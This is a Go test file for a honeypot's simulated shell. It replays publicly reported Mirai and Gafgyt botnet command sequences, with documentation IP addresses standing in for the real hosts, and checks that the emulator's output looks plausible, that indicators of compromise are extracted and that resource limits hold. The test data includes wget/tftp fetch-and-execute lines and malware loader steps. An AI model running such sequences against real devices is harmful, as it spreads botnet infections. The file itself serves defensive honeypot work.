// SPDX-License-Identifier: LicenseRef-CMSD-1.0
// Copyright (c) 2026 CyberMind — Gérald Kerma <devel@cybermind.fr>
// Source-Disclosed License — All rights reserved except as expressly granted.
// See LICENCE-CMSD-1.0.md for terms.

package simule

import (
	"strings"
	"testing"
)

// Textes de commandes PUBLICS (relevés de pots de miel, rapports), réécrits avec des adresses de documentation
// (RFC 5737) ; aucun binaire. Le robot doit pouvoir dérouler sa séquence et ses URL doivent être relevées.

func jouer(t *testing.T, s *Shell, lignes ...string) ([]string, []string) {
	t.Helper()
	var sorties, ioc []string
	for _, l := range lignes {
		r := s.Executer(l)
		sorties = append(sorties, r.Sortie)
		for _, i := range r.IoC {
			ioc = append(ioc, i.Genre+"="+i.Valeur)
		}
	}
	return sorties, ioc
}

func contient(t *testing.T, l []string, x string) {
	t.Helper()
	for _, v := range l {
		if strings.Contains(v, x) {
			return
		}
	}
	t.Fatalf("%q absent de %q", x, l)
}

func TestMiraiSequence(t *testing.T) {
	s := Nouveau("armv7")
	o, ioc := jouer(t, s,
		"enable", "system", "shell", "sh",
		"/bin/busybox ECCHI",
		"/bin/busybox ps; /bin/busybox ECCHI",
		"/bin/busybox cat /proc/mounts; /bin/busybox ECCHI",
		"/bin/busybox echo -e '\\x6b\\x61\\x6d\\x69/dev' > /dev/.nippon; /bin/busybox cat /dev/.nippon; /bin/busybox rm /dev/.nippon",
		"cd /tmp/; >.x; /bin/busybox cp /bin/echo dvrHelper; >dvrHelper; /bin/busybox chmod 777 dvrHelper; /bin/busybox ECCHI",
		"/bin/busybox cat /bin/echo",
		"/bin/busybox wget; /bin/busybox tftp; /bin/busybox ECCHI",
		"/bin/busybox echo -ne '\\x7f\\x45\\x4c\\x46\\x01\\x01\\x01\\x00' >> .x; /bin/busybox ECCHI",
		"./.x; ./dvrHelper telnet.loader; /bin/busybox IHCCE",
	)
	contient(t, o, "ECCHI: applet not found")
	contient(t, o, "kami/dev")
	contient(t, o, "\x7fELF\x01\x01\x01\x00")
	contient(t, o, "\x02\x00\x28\x00") // e_machine ARM, comme un vrai /bin/echo
	contient(t, o, "Usage: wget")
	contient(t, o, "IHCCE: applet not found")
	contient(t, ioc, "binaire=/tmp/.x sha256:")
	contient(t, ioc, "execution=/tmp/.x")
}

func TestGafgytWget(t *testing.T) {
	s := Nouveau("mips")
	_, ioc := jouer(t, s,
		"cd /tmp || cd /var/run || cd /mnt || cd /root || cd /; wget http://192.0.2.10/bins.sh; chmod 777 bins.sh; sh bins.sh; tftp 192.0.2.10 -c get tftp1.sh; chmod 777 tftp1.sh; sh tftp1.sh; tftpget -r tftp2.sh -g 192.0.2.10; rm -rf bins.sh tftp1.sh",
	)
	contient(t, ioc, "url=http://192.0.2.10/bins.sh")
	contient(t, ioc, "url=tftp://192.0.2.10/tftp1.sh")
	contient(t, ioc, "ip=192.0.2.10")
	contient(t, ioc, "fichier=/tmp/bins.sh")
	contient(t, ioc, "execution=/tmp/bins.sh") // faux fichier : jamais interprété comme script réel
}

func TestScriptDeposeInterprete(t *testing.T) {
	s := Nouveau("armv7")
	_, ioc := jouer(t, s,
		"cd /tmp",
		"echo 'cd /tmp; wget http://198.51.100.7:8080/x.arm7 -O a; chmod +x a; ./a' > s.sh",
		"echo 'sh s2.sh' >> s.sh; echo 'sh s.sh' > s2.sh",
		"sh s.sh",
	)
	contient(t, ioc, "script=/tmp/s.sh")
	contient(t, ioc, "url=http://198.51.100.7:8080/x.arm7")
	contient(t, ioc, "fichier=/tmp/a")
	contient(t, ioc, "execution=/tmp/a")
}

func TestOperateursEtVariables(t *testing.T) {
	s := Nouveau("armv7")
	o, _ := jouer(t, s, "false && echo non || echo oui; X=abc; echo ${X}d $X | cat; cat /nope || echo repli")
	if !strings.Contains(o[0], "oui") || strings.Contains(o[0], "non") || !strings.Contains(o[0], "abcd abc") || !strings.Contains(o[0], "repli") {
		t.Fatalf("%q", o[0])
	}
}

func TestPlafonds(t *testing.T) {
	s := Nouveau("armv7")
	gros := strings.Repeat("A", 200000)
	for i := 0; i < 20; i++ {
		s.Executer("echo " + gros + " >> /tmp/g")
	}
	if s.octets > MaxFS {
		t.Fatalf("FS dépassé : %d", s.octets)
	}
	for i := 0; i < 400; i++ {
		s.Executer("touch /tmp/f" + strings.Repeat("x", i%50) + string(rune('a'+i%26)) + "_" + strings.Repeat("y", i/26))
	}
	if len(s.fs) > MaxFichiers {
		t.Fatalf("fichiers : %d", len(s.fs))
	}
	// Récursion infinie : bornée.
	s.Executer("echo 'sh /tmp/r.sh' > /tmp/r.sh")
	s.Executer("sh /tmp/r.sh")
}

func FuzzExecuter(f *testing.F) {
	for _, x := range []string{"echo -e '\\x41' > a; cat a", "a && b || c | d > e >> f < g 2>&1", "'\"\\", "sh -c 'sh -c \"$X\"'", "${", "printf %s%b%% a \\x7f"} {
		f.Add(x)
	}
	f.Fuzz(func(t *testing.T, l string) {
		s := Nouveau("armv7")
		r := s.Executer(l)
		if len(r.Sortie) > 2*MaxSortie {
			t.Fatal("sortie non bornée")
		}
		if s.octets > MaxFS || len(s.fs) > MaxFichiers {
			t.Fatal("FS non borné")
		}
	})
}

func TestRelectureBloquants(t *testing.T) {
	s := Nouveau("armv7")
	s.Executer("dd if=/bin/echo count=4611686018427387904 bs=4") // ne panique pas
	l := "X=AAAAAAAAAAAAAAAA;" + strings.Repeat("X=$X$X$X$X$X$X$X$X;", 50)
	s.Executer(l)
	if len(s.env["X"]) > MaxValeur {
		t.Fatalf("variable non bornée : %d", len(s.env["X"]))
	}
	for i := 0; i < 200; i++ {
		s.Executer("export V" + strings.Repeat("a", i%60) + string(rune('A'+i%26)) + "=1")
	}
	if len(s.env) > MaxVariables {
		t.Fatalf("variables : %d", len(s.env))
	}
	s.Executer("printf '%s' " + strings.Repeat("Z", 4000) + " > /tmp/g; cp /tmp/g /tmp/h")
	r := s.Executer("cat" + strings.Repeat(" /tmp/g", 2000))
	if len(r.Sortie) > 2*MaxSortie {
		t.Fatalf("sortie : %d", len(r.Sortie))
	}
	r = s.Executer("echo -e 'wget http://x\\x1b[31m/\\x00a' > /tmp/s; sh /tmp/s")
	r = s.Executer("sh /tmp/s")
	for _, i := range r.IoC {
		for _, c := range []byte(i.Valeur) {
			if c < 0x20 {
				t.Fatalf("IoC non assaini : %q", i.Valeur)
			}
		}
	}
	if o := s.Executer("X=1; echo '$X' \"$X\"").Sortie; !strings.Contains(o, "$X 1") {
		t.Fatalf("guillemets simples : %q", o)
	}
}
